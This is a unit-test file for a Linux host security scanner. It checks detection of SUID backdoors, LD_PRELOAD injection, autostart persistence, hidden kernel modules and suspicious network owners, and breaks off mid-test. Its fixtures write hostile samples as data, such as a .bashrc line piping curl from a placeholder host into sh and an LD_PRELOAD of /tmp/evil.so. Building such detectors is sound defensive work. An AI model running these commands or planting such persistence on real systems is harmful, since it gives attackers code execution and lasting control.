"""Unit tests for sysguard (stdlib unittest, no external deps).

Run with:  python -m unittest discover -s sysguard/tests
"""

from __future__ import annotations

import contextlib
import io
import json
import os
import socket
import struct
import tempfile
import unittest
from unittest import mock

from sysguard import baseline, cli, detectors, engine, netinfo, procinfo
from sysguard.findings import Finding, Severity


def _lstat_as_root(real_lstat):
    """Wrap os.lstat so the inspected files look owned by root (uid 0),
    letting SUID-root checks fire without needing a real root-owned file."""
    def fake(path, *a, **k):
        st = real_lstat(path, *a, **k)
        return os.stat_result(
            (st.st_mode, st.st_ino, st.st_dev, st.st_nlink, 0,
             st.st_gid, st.st_size, st.st_atime, st.st_mtime, st.st_ctime)
        )
    return fake


class FindingTests(unittest.TestCase):
    def test_to_dict_serialises_severity_as_label(self):
        f = Finding("cat", "title", Severity.HIGH, "detail")
        d = f.to_dict()
        self.assertEqual(d["severity"], "HIGH")
        self.assertEqual(d["category"], "cat")

    def test_severity_ordering(self):
        self.assertGreater(Severity.HIGH, Severity.LOW)
        self.assertLess(Severity.INFO, Severity.MEDIUM)


class NetInfoTests(unittest.TestCase):
    def test_decode_ipv4_addr(self):
        # 127.0.0.1:8080 -> little-endian hex of the address + hex port.
        packed = socket.inet_aton("127.0.0.1")
        little = struct.pack("<I", struct.unpack(">I", packed)[0])
        token = f"{little.hex().upper()}:{8080:04X}"
        ip, port = netinfo._decode_addr(token, ipv6=False)
        self.assertEqual(ip, "127.0.0.1")
        self.assertEqual(port, 8080)

    def test_is_loopback(self):
        self.assertTrue(netinfo.is_loopback("127.0.0.1"))
        self.assertTrue(netinfo.is_loopback("::1"))
        self.assertFalse(netinfo.is_loopback("8.8.8.8"))

    def test_parse_file_handles_missing(self):
        self.assertEqual(netinfo._parse_file("/nonexistent/path", "tcp", False), [])


class DetectorContractTests(unittest.TestCase):
    """Every detector must return a list of Findings and never raise."""

    def test_all_detectors_return_findings(self):
        for name, fn in detectors.ALL_DETECTORS.items():
            with self.subTest(detector=name):
                result = fn()
                self.assertIsInstance(result, list)
                for item in result:
                    self.assertIsInstance(item, Finding)


class SuidDetectorTests(unittest.TestCase):
    def test_flags_unknown_suid_binary(self):
        with tempfile.TemporaryDirectory() as d:
            fake = os.path.join(d, "totally-not-normal-suid")
            with open(fake, "w") as fh:
                fh.write("#!/bin/sh\n")
            os.chmod(fake, 0o4755)  # SUID bit set
            # Pretend the file is owned by root so the check fires.
            real_lstat = os.lstat

            def fake_lstat(path, *a, **k):
                st = real_lstat(path, *a, **k)
                if path == fake:
                    return os.stat_result(
                        (st.st_mode, st.st_ino, st.st_dev, st.st_nlink,
                         0, st.st_gid, st.st_size, st.st_atime,
                         st.st_mtime, st.st_ctime)
                    )
                return st

            with mock.patch.object(detectors, "_SUID_BIN_ZONES", (("local", (d,)),)), \
                 mock.patch.object(detectors, "_SUID_FORBIDDEN_DIRS", ()), \
                 mock.patch("os.lstat", side_effect=fake_lstat):
                findings = detectors.detect_suid()
            titles = [f.title for f in findings]
            self.assertTrue(any("totally-not-normal-suid" in t for t in titles))

    def test_common_name_in_os_dir_is_not_reported_but_in_temp_is_high(self):
        # 'su' is expected in an OS dir, but a SUID-root 'su' dropped in a
        # world-writable dir is a backdoor and must be flagged HIGH.
        def scan_zone(zone_dirs, forbidden):
            with mock.patch.object(detectors, "_SUID_BIN_ZONES", zone_dirs), \
                 mock.patch.object(detectors, "_SUID_FORBIDDEN_DIRS", forbidden), \
                 mock.patch("os.lstat", side_effect=_lstat_as_root(os.lstat)):
                return detectors.detect_suid()

        with tempfile.TemporaryDirectory() as osd, tempfile.TemporaryDirectory() as tmp:
            for d in (osd, tmp):
                p = os.path.join(d, "su")
                with open(p, "w") as fh:
                    fh.write("#!/bin/sh\n")
                os.chmod(p, 0o4755)
            # 'su' in an OS dir: expected, not reported.
            self.assertEqual(scan_zone((("os", (osd,)),), ()), [])
            # 'su' in a forbidden/temp dir: HIGH.
            forbidden = scan_zone((), (tmp,))
            self.assertEqual(len(forbidden), 1)
            self.assertEqual(forbidden[0].severity, Severity.HIGH)
            self.assertEqual(forbidden[0].evidence["path"], os.path.join(tmp, "su"))

    def test_common_name_in_local_dir_is_flagged_as_masquerade(self):
        # 'su' under /usr/local-style dir shadows the real one on PATH -> HIGH.
        with tempfile.TemporaryDirectory() as local:
            p = os.path.join(local, "su")
            with open(p, "w") as fh:
                fh.write("#!/bin/sh\n")
            os.chmod(p, 0o4755)
            with mock.patch.object(detectors, "_SUID_BIN_ZONES", (("local", (local,)),)), \
                 mock.patch.object(detectors, "_SUID_FORBIDDEN_DIRS", ()), \
                 mock.patch("os.lstat", side_effect=_lstat_as_root(os.lstat)):
                findings = detectors.detect_suid()
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].severity, Severity.HIGH)
            self.assertIn("masquerade", findings[0].title.lower())


class WritablePathTests(unittest.TestCase):
    def test_flags_world_writable_path_dir(self):
        with tempfile.TemporaryDirectory() as d:
            os.chmod(d, 0o777)  # world-writable, no sticky bit
            with mock.patch.dict(os.environ, {"PATH": d}), \
                 mock.patch("sysguard.procinfo.on_windows_mount", return_value=False):
                findings = detectors.detect_writable_path()
            match = [f for f in findings if d in f.evidence.get("dir", "")]
            self.assertTrue(match)
            self.assertEqual(match[0].severity, Severity.HIGH)

    def test_wsl_windows_mount_is_downranked(self):
        # A WSL Windows drive reports 0777; that must not be a HIGH finding.
        with tempfile.TemporaryDirectory() as d:
            os.chmod(d, 0o777)
            with mock.patch.dict(os.environ, {"PATH": d}), \
                 mock.patch("sysguard.procinfo.on_windows_mount", return_value=True):
                findings = detectors.detect_writable_path()
            match = [f for f in findings if d in f.evidence.get("dir", "")]
            self.assertTrue(match)
            self.assertEqual(match[0].severity, Severity.INFO)
            self.assertTrue(match[0].evidence["wsl_windows_mount"])


class WslHelperTests(unittest.TestCase):
    def test_on_windows_mount_matches_drive_letters_only(self):
        from sysguard import procinfo
        with mock.patch.object(procinfo, "is_wsl", return_value=True):
            self.assertTrue(procinfo.on_windows_mount("/mnt/c/Users/x"))
            self.assertFalse(procinfo.on_windows_mount("/mnt/data/x"))  # not a letter
            self.assertFalse(procinfo.on_windows_mount("/usr/bin"))
        with mock.patch.object(procinfo, "is_wsl", return_value=False):
            self.assertFalse(procinfo.on_windows_mount("/mnt/c/Users/x"))


class LdPreloadTests(unittest.TestCase):
    def test_lib_is_suspect(self):
        self.assertTrue(detectors._lib_is_suspect("/tmp/evil.so")[0])        # temp dir
        self.assertTrue(detectors._lib_is_suspect("relative.so")[0])         # relative
        self.assertTrue(detectors._lib_is_suspect("/no/such/lib_xyz.so")[0]) # missing
        # An existing, absolute path outside the suspect dirs is NOT flagged.
        # (/tmp and /home are themselves suspect, so we use a system path.)
        safe = "/bin/sh"
        if os.path.exists(safe):
            self.assertFalse(detectors._lib_is_suspect(safe)[0])

    def test_split_preload_spaces_and_colons(self):
        self.assertEqual(
            detectors._split_preload("a.so:b.so c.so"), ["a.so", "b.so", "c.so"]
        )

    def test_process_env_preload_is_aggregated_and_high(self):
        fake_procs = [procinfo.Process(pid=10), procinfo.Process(pid=11)]
        with mock.patch.object(procinfo, "all_processes", return_value=fake_procs), \
             mock.patch.object(procinfo, "read_environ",
                               return_value={"LD_PRELOAD": "/tmp/evil.so"}), \
             mock.patch("os.path.isfile", return_value=False), \
             mock.patch("glob.glob", return_value=[]), \
             mock.patch("os.path.expanduser", return_value="/no/such/home"):
            findings = detectors.detect_ld_preload()
        preload = [f for f in findings if f.evidence.get("variable") == "LD_PRELOAD"]
        self.assertEqual(len(preload), 1, "two PIDs with same value -> one finding")
        self.assertEqual(preload[0].severity, Severity.HIGH)  # library is in /tmp
        self.assertEqual(sorted(preload[0].evidence["pids"]), [10, 11])

    def test_persisted_in_rc_file_but_comment_ignored(self):
        with tempfile.TemporaryDirectory() as home:
            with open(os.path.join(home, ".bashrc"), "w") as fh:
                fh.write("# LD_PRELOAD=should_be_ignored\n")
                fh.write("export LD_PRELOAD=/tmp/evil.so\n")
            with open(os.path.join(home, ".profile"), "w") as fh:
                fh.write("# just a comment mentioning LD_PRELOAD=foo\n")
            only_rc = lambda p: p.endswith((".bashrc", ".profile"))  # noqa: E731
            with mock.patch.object(procinfo, "all_processes", return_value=[]), \
                 mock.patch("os.path.isfile", side_effect=only_rc), \
                 mock.patch("glob.glob", return_value=[]), \
                 mock.patch("os.path.expanduser", return_value=home):
                findings = detectors.detect_ld_preload()
            persisted_paths = {f.evidence["path"] for f in findings if "persisted" in f.title}
            self.assertIn(os.path.join(home, ".bashrc"), persisted_paths)
            self.assertNotIn(os.path.join(home, ".profile"), persisted_paths)


class BaselineIdentityTests(unittest.TestCase):
    """What one scan calls "the same finding" as another scan.

    Two different threats must never share an identity: the second one would
    be taken for the first and not be reported. And the same thing must keep
    its identity when only volatile details (PIDs, ports) change.
    """

    def new_findings(self, before, after):
        base = {
            "findings": [
                {"fingerprint": f.fingerprint(), "finding": f.to_dict()} for f in before
            ]
        }
        return baseline.diff_findings(after, base).new

    # --- processes ----------------------------------------------------------

    def suspicious(self, *procs):
        with mock.patch.object(procinfo, "all_processes", return_value=list(procs)):
            return detectors.detect_suspicious_processes()

    def test_process_with_the_same_name_elsewhere_is_new(self):
        a = procinfo.Process(pid=10, comm="helper", exe="/tmp/a/helper", cmdline="helper")
        b = procinfo.Process(pid=11, comm="helper", exe="/dev/shm/helper", cmdline="helper")
        new = self.new_findings(self.suspicious(a), self.suspicious(a, b))
        self.assertEqual([f.evidence["exe"] for f in new], ["/dev/shm/helper"])

    def test_restarted_process_is_not_new(self):
        a = procinfo.Process(pid=10, comm="helper", exe="/tmp/a/helper", cmdline="helper")
        again = procinfo.Process(pid=999, comm="helper", exe="/tmp/a/helper", cmdline="helper")
        self.assertEqual(self.new_findings(self.suspicious(a), self.suspicious(again)), [])

    def test_deleting_the_binary_of_a_running_process_is_new(self):
        a = procinfo.Process(pid=10, comm="helper", exe="/tmp/a/helper", cmdline="helper")
        gone = procinfo.Process(pid=10, comm="helper", exe="/tmp/a/helper", cmdline="helper",
                                exe_deleted=True)
        self.assertEqual(len(self.new_findings(self.suspicious(a), self.suspicious(gone))), 1)

    def input_readers(self, *procs):
        with mock.patch.object(procinfo, "all_processes", return_value=list(procs)):
            return detectors.detect_input_monitors()

    def test_input_reader_with_a_known_name_elsewhere_is_new(self):
        dev = ["/dev/input/event3"]
        real = procinfo.Process(pid=5, comm="Xorg", exe="/usr/lib/xorg/Xorg",
                                cmdline="Xorg", open_paths=dev)
        fake = procinfo.Process(pid=6, comm="Xorg", exe="/home/u/.cache/Xorg",
                                cmdline="Xorg", open_paths=dev)
        new = self.new_findings(self.input_readers(real), self.input_readers(real, fake))
        self.assertEqual([f.evidence["exe"] for f in new], ["/home/u/.cache/Xorg"])

    def test_another_script_of_the_same_interpreter_is_new(self):
        dev = ["/dev/input/event3"]
        py = "/usr/bin/python3.13"
        pad = procinfo.Process(pid=5, comm="python3", exe=py,
                               cmdline="python3 /opt/gamepad.py", open_paths=dev)
        log = procinfo.Process(pid=6, comm="python3", exe=py,
                               cmdline="python3 /opt/other.py", open_paths=dev)
        new = self.new_findings(self.input_readers(pad), self.input_readers(pad, log))
        self.assertEqual([f.evidence["cmdline"] for f in new], ["python3 /opt/other.py"])

    def test_unreadable_executables_are_told_apart_by_command_line(self):
        dev = ["/dev/input/event3"]
        a = procinfo.Process(pid=5, comm="daemon", cmdline="daemon --a", open_paths=dev)
        b = procinfo.Process(pid=6, comm="daemon", cmdline="daemon --b", open_paths=dev)
        self.assertEqual(len(self.new_findings(self.input_readers(a), self.input_readers(a, b))), 1)

    # --- network --------------------------------------------------------------

    def network(self, conns, procs):
        owners = {c.inode: pid for c, pid in conns}
        by_pid = {p.pid: p for p in procs}
        with mock.patch.object(netinfo, "all_connections", return_value=[c for c, _ in conns]), \
             mock.patch.object(procinfo, "socket_inode_to_pid", return_value=owners), \
             mock.patch.object(procinfo, "read_process",
                               side_effect=lambda pid, **k: by_pid.get(pid)):
            return detectors.detect_network()

    @staticmethod
    def conn(inode, state, local=("0.0.0.0", 4444), remote=("203.0.113.9", 443)):
        c = mock.Mock(spec=["proto", "local_ip", "local_port", "remote_ip", "remote_port",
                            "state", "inode"])
        c.proto, c.state, c.inode = "tcp", state, inode
        c.local_ip, c.local_port = local
        c.remote_ip, c.remote_port = remote
        return c

    def test_connection_to_a_known_address_by_another_program_is_new(self):
        browser = procinfo.Process(pid=20, comm="browser", exe="/usr/bin/browser")
        spy = procinfo.Process(pid=21, comm="browser", exe="/home/u/.x/browser")
        one = (self.conn(1, "ESTABLISHED"), 20)
        two = (self.conn(2, "ESTABLISHED"), 21)
        new = self.new_findings(self.network([one], [browser]),
                                self.network([one, two], [browser, spy]))
        self.assertEqual(len(new), 1)

    def test_reconnecting_from_another_port_and_pid_is_not_new(self):
        before = procinfo.Process(pid=20, comm="browser", exe="/usr/bin/browser")
        after = procinfo.Process(pid=77, comm="browser", exe="/usr/bin/browser")
        a = (self.conn(1, "ESTABLISHED", local=("10.0.0.2", 50000)), 20)
        b = (self.conn(9, "ESTABLISHED", local=("10.0.0.2", 50777)), 77)
        self.assertEqual(
            self.new_findings(self.network([a], [before]), self.network([b], [after])), [])

    def test_port_taken_over_by_another_program_is_new(self):
        sshd = procinfo.Process(pid=20, comm="sshd", exe="/usr/sbin/sshd")
        fake = procinfo.Process(pid=21, comm="sshd", exe="/tmp/sshd")
        self.assertEqual(len(self.new_findings(
            self.network([(self.conn(1, "LISTEN"), 20)], [sshd]),
            self.network([(self.conn(1, "LISTEN"), 21)], [fake]))), 1)

    def test_loopback_port_opened_to_the_network_is_new(self):
        db = procinfo.Process(pid=20, comm="db", exe="/usr/bin/db")
        self.assertEqual(len(self.new_findings(
            self.network([(self.conn(1, "LISTEN", local=("127.0.0.1", 5432)), 20)], [db]),
            self.network([(self.conn(1, "LISTEN", local=("0.0.0.0", 5432)), 20)], [db]))), 1)

    # --- files that make things start by themselves ------------------------------

    def persistence(self, home, crontab=""):
        out = mock.Mock(returncode=0 if crontab else 1, stdout=crontab)
        with mock.patch("os.path.expanduser", return_value=home), \
             mock.patch.object(detectors.subprocess, "run", return_value=out):
            return detectors.detect_persistence()

    @staticmethod
    def put(home, name, text):
        path = os.path.join(home, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as fh:
            fh.write(text)

    def test_changed_files_are_new_and_unchanged_ones_are_not(self):
        cases = {
            ".config/autostart/app.desktop":
                ("[Desktop Entry]\nExec=/usr/bin/app\n", "[Desktop Entry]\nExec=/tmp/app\n"),
            ".config/systemd/user/app.service":
                ("[Service]\nExecStart=/usr/bin/app\n", "[Service]\nExecStart=/tmp/app\n"),
            ".bashrc":
                ("curl http://a.example | sh\n",
                 "curl http://a.example | sh\ncurl http://b.example | sh\n"),
        }
        for name, (old, changed) in cases.items():
            with self.subTest(file=name), tempfile.TemporaryDirectory() as home:
                self.put(home, name, old)
                before = self.persistence(home)
                self.assertEqual(self.new_findings(before, self.persistence(home)), [])
                self.put(home, name, changed)
                self.assertEqual(len(self.new_findings(before, self.persistence(home))), 1)

    def test_job_added_to_an_existing_crontab_is_new(self):
        with tempfile.TemporaryDirectory() as home:
            before = self.persistence(home, "0 5 * * * /usr/bin/backup\n")
            same = self.persistence(home, "0 5 * * * /usr/bin/backup\n")
            more = self.persistence(home, "0 5 * * * /usr/bin/backup\n* * * * * /opt/x\n")
        self.assertEqual(self.new_findings(before, same), [])
        self.assertEqual(len(self.new_findings(before, more)), 1)

    def test_suid_binary_with_the_same_name_in_another_directory_is_new(self):
        def scan(*dirs):
            def as_root(path, *a, **k):
                st = real_lstat(path, *a, **k)
                return os.stat_result((st.st_mode, st.st_ino, st.st_dev, st.st_nlink, 0,
                                       st.st_gid, st.st_size, st.st_atime, st.st_mtime,
                                       st.st_ctime))
            with mock.patch.object(detectors, "_SUID_BIN_ZONES", (("local", dirs),)), \
                 mock.patch.object(detectors, "_SUID_FORBIDDEN_DIRS", ()), \
                 mock.patch("os.lstat", side_effect=as_root):
                return detectors.detect_suid()

        real_lstat = os.lstat
        with tempfile.TemporaryDirectory() as a, tempfile.TemporaryDirectory() as b:
            for d in (a, b):
                self.put(d, "tool", "#!/bin/sh\n")
                os.chmod(os.path.join(d, "tool"), 0o4755)
            new = self.new_findings(scan(a), scan(a, b))
            self.assertEqual([f.evidence["path"] for f in new], [os.path.join(b, "tool")])

    def test_persisted_preload_with_another_library_is_new(self):
        def scan(home):
            with mock.patch.object(procinfo, "all_processes", return_value=[]), \
                 mock.patch("os.path.isfile", side_effect=lambda p: p.endswith(".bashrc")), \
                 mock.patch("glob.glob", return_value=[]), \
                 mock.patch("os.path.expanduser", return_value=home):
                return detectors.detect_ld_preload()

        with tempfile.TemporaryDirectory() as home:
            self.put(home, ".bashrc", "export LD_PRELOAD=/usr/lib/libgood.so\n")
            before = scan(home)
            self.assertEqual(self.new_findings(before, scan(home)), [])
            self.put(home, ".bashrc", "export LD_PRELOAD=/tmp/evil.so\n")
            self.assertEqual(len(self.new_findings(before, scan(home))), 1)

    def test_identities_do_not_carry_command_lines(self):
        # They end up in baseline files and reports; a command line can hold a password.
        dev = ["/dev/input/event3"]
        p = procinfo.Process(pid=5, comm="python3", exe="/usr/bin/python3",
                             cmdline="python3 x.py --password=hunter2", open_paths=dev)
        self.assertNotIn("hunter2", self.input_readers(p)[0].fingerprint())


class BaselineFileTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.path = os.path.join(tmp.name, "sub", "baseline.json")

    def scan(self, *findings, root=False):
        result = engine.ScanResult()
        result.findings = list(findings)
        result.ran_as_root = root
        return result

    def run_cli(self, *argv, result):
        out, err = io.StringIO(), io.StringIO()
        with mock.patch.object(cli, "run_scan", return_value=result), \
             contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = cli.main(list(argv))
        return code, out.getvalue(), err.getvalue()

    def test_round_trip(self):
        f = Finding("cat", "title", Severity.HIGH, "detail", key="k")
        baseline.save_baseline(self.scan(f), self.path)
        diff = baseline.diff_findings([f], baseline.load_baseline(self.path))
        self.assertEqual((diff.new, diff.resolved, diff.changed), ([], [], []))
        self.assertEqual(diff.unchanged, [f])

    def test_new_resolved_and_changed(self):
        old = Finding("c", "old", Severity.HIGH, "d")
        low = Finding("c", "same", Severity.LOW, "d")
        high = Finding("c", "same", Severity.HIGH, "d")
        add = Finding("c", "added", Severity.MEDIUM, "d")
        baseline.save_baseline(self.scan(old, low), self.path)
        diff = baseline.diff_findings([high, add], baseline.load_baseline(self.path))
        self.assertEqual([f.title for f in diff.new], ["added"])
        self.assertEqual([d["title"] for d in diff.resolved], ["old"])
        self.assertEqual([(o, f.title) for o, f in diff.changed], [("LOW", "same")])
        self.assertTrue(diff.has_new_actionable())

    def test_file_of_another_format_version_is_refused(self):
        # Its identities mean something else: everything would look new.
        baseline.save_baseline(self.scan(), self.path)
        with open(self.path) as fh:
            data = json.load(fh)
        data["baseline_version"] = 1
        with open(self.path, "w") as fh:
            json.dump(data, fh)
        with self.assertRaises(ValueError):
            baseline.load_baseline(self.path)
        code, _, err = self.run_cli("--baseline", self.path, result=self.scan())
        self.assertEqual(code, 1)
        self.assertIn("save a new baseline", err)

    def test_malformed_file_is_refused(self):
        os.makedirs(os.path.dirname(self.path))
        for text in ("[]", "{}", "not json"):
            with open(self.path, "w") as fh:
                fh.write(text)
            with self.subTest(text=text):
                code, _, err = self.run_cli("--baseline", self.path, result=self.scan())
                self.assertEqual(code, 1)
                self.assertIn("Could not read baseline", err)

    def test_cli_exit_codes(self):
        f = Finding("c", "t", Severity.HIGH, "d")
        self.assertEqual(self.run_cli("--save-baseline", self.path, result=self.scan(f))[0], 0)
        self.assertEqual(self.run_cli("--baseline", self.path, result=self.scan(f))[0], 0)
        g = Finding("c", "t", Severity.HIGH, "d", key="another one")
        code, out, _ = self.run_cli("--baseline", self.path, result=self.scan(f, g))
        self.assertEqual(code, 2)
        self.assertIn("NEW: 1", out)

    def test_scans_with_different_privileges_are_pointed_out(self):
        # Without root the owners of sockets are not visible, so they do not match.
        baseline.save_baseline(self.scan(root=True), self.path)
        _, out, _ = self.run_cli("--baseline", self.path, result=self.scan(root=False))
        self.assertIn("root", out)
        _, out, _ = self.run_cli("--baseline", self.path, "--json", result=self.scan(root=False))
        self.assertTrue(json.loads(out)["privilege_mismatch"])
        _, out, _ = self.run_cli("--baseline", self.path, "--json", result=self.scan(root=True))
        self.assertFalse(json.loads(out)["privilege_mismatch"])


class EngineTests(unittest.TestCase):
    def test_run_scan_aggregates_and_times(self):
        result = engine.run_scan()
        self.assertGreaterEqual(result.duration, 0.0)
        self.assertIsInstance(result.counts(), dict)
        self.assertIsInstance(result.to_dict(), dict)

    def test_one_bad_detector_does_not_abort(self):
        boom = {"boom": lambda: (_ for _ in ()).throw(RuntimeError("boom"))}
        with mock.patch.object(engine, "ALL_DETECTORS", boom):
            result = engine.run_scan(["boom"])
        self.assertEqual(len(result.errors), 1)
        self.assertEqual(result.findings, [])

    def test_selected_subset(self):
        result = engine.run_scan(["network"])
        # Should not raise and should produce a well-formed result.
        self.assertIsInstance(result.sorted_findings(), list)


class KernelModuleTests(unittest.TestCase):
    """The kernel-module check, driven by fake /proc and /sys trees."""

    def setUp(self):
        from sysguard import kmods
        self.kmods = kmods
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = self.tmp.name
        self.proc_modules = os.path.join(self.root, "proc_modules")
        self.sys_module = os.path.join(self.root, "sys_module")
        self.tainted = os.path.join(self.root, "tainted")
        self.dep = os.path.join(self.root, "modules.dep")
        os.makedirs(self.sys_module)
        self.write(self.proc_modules, "")
        self.write(self.tainted, "0\n")
        self.write(self.dep, "")
        self.boot = os.path.join(self.root, "boot_modules")
        patches = [
            mock.patch.object(kmods, "PROC_MODULES", self.proc_modules),
            mock.patch.object(kmods, "SYS_MODULE_DIR", self.sys_module),
            mock.patch.object(kmods, "PROC_TAINTED", self.tainted),
            mock.patch.object(kmods, "modules_dep_path", lambda: self.dep),
            mock.patch.object(kmods, "BOOT_MODULE_FILES", (self.boot,)),
            mock.patch.object(kmods, "BOOT_MODULE_GLOBS", ()),
        ]
        for p in patches:
            p.start()
            self.addCleanup(p.stop)

    @staticmethod
    def write(path, text):
        with open(path, "w") as fh:
            fh.write(text)

    def add_sysfs(self, name, loadable=True):
        d = os.path.join(self.sys_module, name)
        os.makedirs(d, exist_ok=True)
        if loadable:
            self.write(os.path.join(d, "initstate"), "live\n")

    def run_check(self):
        return self.kmods.detect_kernel_modules()

    def titles(self, findings):
        return [f.title for f in findings]

    def test_healthy_system_has_no_findings(self):
        self.write(self.proc_modules, "kvm 1007616 0 - Live 0x0\next4 999 1 - Live 0x0\n")
        self.write(self.dep, "kernel/arch/x86/kvm/kvm.ko.zst:\nkernel/fs/ext4/ext4.ko.xz:\n")
        self.add_sysfs("kvm")
        self.add_sysfs("ext4")
        self.assertEqual(self.run_check(), [])

    def test_parse_proc_modules_reads_taint_flags(self):
        self.write(
            self.proc_modules,
            "plain 16 0 - Live 0x0\nnvidia 99 3 nvidia_uvm, Live 0x0 (PO)\n"
            "my-mod 1 0 - Live 0x0 (OE)\n",
        )
        mods = self.kmods.read_proc_modules()
        self.assertEqual(mods["plain"], "")
        self.assertEqual(mods["nvidia"], "PO")
        self.assertEqual(mods["my_mod"], "OE")  # '-' normalised to '_'

    def test_module_hidden_from_proc_but_in_sysfs_is_high(self):
        self.write(self.proc_modules, "kvm 1 0 - Live 0x0\n")
        self.add_sysfs("kvm")
        self.add_sysfs("sneaky")  # in sysfs, not in /proc/modules
        found = [f for f in self.run_check() if "Hidden" in f.title]
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, Severity.HIGH)
        self.assertEqual(found[0].evidence["module"], "sneaky")

    def test_builtin_code_without_initstate_is_not_hidden(self):
        self.add_sysfs("printk", loadable=False)  # built-in: no initstate file
        self.assertEqual([f for f in self.run_check() if "Hidden" in f.title], [])

    def test_module_loaded_during_the_check_is_not_reported_hidden(self):
        # Not in the first listing, in sysfs, and present when re-listed:
        # it was loaded mid-scan, not hidden.
        self.add_sysfs("latecomer")
        first_listing = {}  # taken before the module appeared
        with mock.patch.object(
            self.kmods, "read_proc_modules", lambda: {"latecomer": ""}  # the re-list
        ):
            found = self.kmods._hidden_modules(first_listing)
        self.assertEqual(found, [])
        # ...whereas a module that never shows up in either listing is hidden.
        with mock.patch.object(self.kmods, "read_proc_modules", lambda: {}):
            self.assertEqual(self.kmods._hidden_modules(first_listing), ["latecomer"])

    def test_module_outside_installed_tree_is_medium(self):
        self.write(self.proc_modules, "kvm 1 0 - Live 0x0\nrootkit 1 0 - Live 0x0\n")
        self.write(self.dep, "kernel/arch/x86/kvm/kvm.ko:\n")
        found = [f for f in self.run_check() if "outside the installed tree" in f.title]
        self.assertEqual([f.evidence["module"] for f in found], ["rootkit"])
        self.assertEqual(found[0].severity, Severity.MEDIUM)

    def test_foreign_check_is_skipped_without_modules_dep(self):
        os.remove(self.dep)  # stock WSL kernels have no installed tree
        self.write(self.proc_modules, "whatever 1 0 - Live 0x0\n")
        self.assertEqual(self.run_check(), [])

    def test_modules_dep_names_ignore_compression_and_dashes(self):
        self.write(self.dep, "updates/dkms/my-driver.ko.zst:\nkernel/x/y.ko.gz: z.ko\n")
        self.assertEqual(self.kmods.read_modules_dep(), {"my_driver", "y"})

    def test_unsigned_out_of_tree_module_is_low_and_forced_is_medium(self):
        self.write(
            self.proc_modules,
            "vendor 1 0 - Live 0x0 (OE)\nforced 1 0 - Live 0x0 (F)\n",
        )
        self.write(self.dep, "a/vendor.ko:\nb/forced.ko:\n")
        by_name = {f.evidence["module"]: f for f in self.run_check() if "Flagged" in f.title}
        self.assertEqual(by_name["vendor"].severity, Severity.LOW)
        self.assertEqual(by_name["forced"].severity, Severity.MEDIUM)

    def test_kernel_taint_severity_depends_on_the_bit(self):
        self.write(self.tainted, str(1 << 12))  # out-of-tree module loaded
        f = [x for x in self.run_check() if x.title == "Kernel is tainted"][0]
        self.assertEqual(f.severity, Severity.LOW)
        self.write(self.tainted, str(1 << 9))  # a kernel warning: not about trust
        f = [x for x in self.run_check() if x.title == "Kernel is tainted"][0]
        self.assertEqual(f.severity, Severity.INFO)

    def test_boot_module_list_ignores_comments_and_flags_foreign_names(self):
        self.write(self.dep, "kernel/a/loop.ko:\n")
        self.write(self.boot, "# a comment\nloop\nevil_mod\n")
        found = [f for f in self.run_check() if f.title.startswith("Modules loaded at boot")]
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].evidence["modules"], ["loop", "evil_mod"])
        self.assertEqual(found[0].evidence["not_installed"], ["evil_mod"])
        self.assertEqual(found[0].severity, Severity.MEDIUM)

    def test_boot_module_file_with_only_comments_is_silent(self):
        self.write(self.boot, "# nothing here\n\n")
        self.assertEqual(self.run_check(), [])

    def test_identities_name_the_module_and_are_stable(self):
        self.write(self.proc_modules, "a 1 0 - Live 0x0 (O)\nb 1 0 - Live 0x0 (O)\n")
        self.write(self.dep, "x/a.ko:\nx/b.ko:\n")
        first = {f.fingerprint() for f in self.run_check()}
        second = {f.fingerprint() for f in self.run_check()}
        self.assertEqual(first, second)
        self.assertEqual(len(first), 2)  # one per module, not one shared identity

    def test_registered_with_the_engine(self):
        self.assertIn("kernel-module", detectors.ALL_DETECTORS)


class AllowlistTests(unittest.TestCase):
    def setUp(self):
        from sysguard import allowlist
        self.al = allowlist
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.dir = self.tmp.name
        self.list_path = os.path.join(self.dir, "allow.json")

    def make_file(self, name, content=b"payload"):
        path = os.path.join(self.dir, name)
        with open(path, "wb") as fh:
            fh.write(content)
        return path

    def suid_finding(self, path, severity=Severity.HIGH):
        return Finding("privilege", f"SUID {path}", severity, "detail",
                       {"path": path}, key=f"privilege|suid|{path}")

    # -- hashing ---------------------------------------------------------
    def test_sha256_file_hashes_content_not_name(self):
        a = self.make_file("a", b"same")
        b = self.make_file("b", b"same")
        c = self.make_file("c", b"different")
        self.assertEqual(self.al.sha256_file(a), self.al.sha256_file(b))
        self.assertNotEqual(self.al.sha256_file(a), self.al.sha256_file(c))
        self.assertEqual(len(self.al.sha256_file(a)), 64)

    def test_sha256_file_refuses_directories_and_missing_files(self):
        self.assertIsNone(self.al.sha256_file(self.dir))
        self.assertIsNone(self.al.sha256_file(os.path.join(self.dir, "nope")))

    def test_sha256_file_refuses_oversized_files(self):
        path = self.make_file("big", b"x" * 100)
        with mock.patch.object(self.al, "MAX_HASH_BYTES", 10):
            self.assertIsNone(self.al.sha256_file(path))

    def test_running_image_hash_and_pid_reuse_guard(self):
        me = os.getpid()
        exe = os.readlink(f"/proc/{me}/exe")
        self.assertEqual(len(self.al.sha256_running_image(me, exe) or ""), 64)
        # The link no longer points where the scan said: do not hash it.
        self.assertIsNone(self.al.sha256_running_image(me, "/not/the/program"))
        self.assertIsNone(self.al.sha256_running_image(2 ** 22 + 12345, exe))

    # -- the file --------------------------------------------------------
    def test_missing_allowlist_is_empty_but_bad_ones_are_refused(self):
        self.assertEqual(self.al.load_allowlist(self.list_path), {})
        with open(self.list_path, "w") as fh:
            fh.write("{not json")
        with self.assertRaises(ValueError):
            self.al.load_allowlist(self.list_path)
        with open(self.list_path, "w") as fh:
            fh.write('{"allowlist_version": 99, "entries": {}}')
        with self.assertRaises(ValueError):
            self.al.load_allowlist(self.list_path)

    def test_add_file_round_trip_and_junk_entries_dropped(self):
        f = self.make_file("tool", b"trusted build")
        digest = self.al.add_file(f, self.list_path, "my tool")
